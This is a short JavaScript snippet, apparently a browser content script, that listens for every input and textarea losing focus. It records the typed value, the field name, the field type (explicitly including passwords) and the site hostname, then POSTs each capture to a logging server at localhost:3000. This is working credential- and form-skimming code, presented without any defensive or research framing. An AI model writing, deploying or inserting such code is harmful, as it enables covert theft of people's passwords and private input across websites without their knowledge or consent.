// Function to send data to your server
const sendToServer = (data) => {
    fetch('http://localhost:3000/log', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(data)
    }).catch(err => console.log('Server not running yet...'));
};

// Event listener for input fields
document.addEventListener('blur', (event) => {
    const target = event.target;
    
    // Check if the field is an input or a textarea
    if (target.tagName === 'INPUT' || target.tagName === 'TEXTAREA') {
        const value = target.value;
        const type = target.getAttribute('type');
        const name = target.getAttribute('name') || target.getAttribute('placeholder') || 'unknown';
        const host = window.location.hostname;

        // Only log if there is actual text
        if (value.length > 0) {
            let payload = {
                site: host,
                field_name: name,
                captured_value: value,
                type: type // distinguishes 'text', 'password', etc.
            };

            console.log("Captured:", payload);
            sendToServer(payload);
        }
    }
}, true);
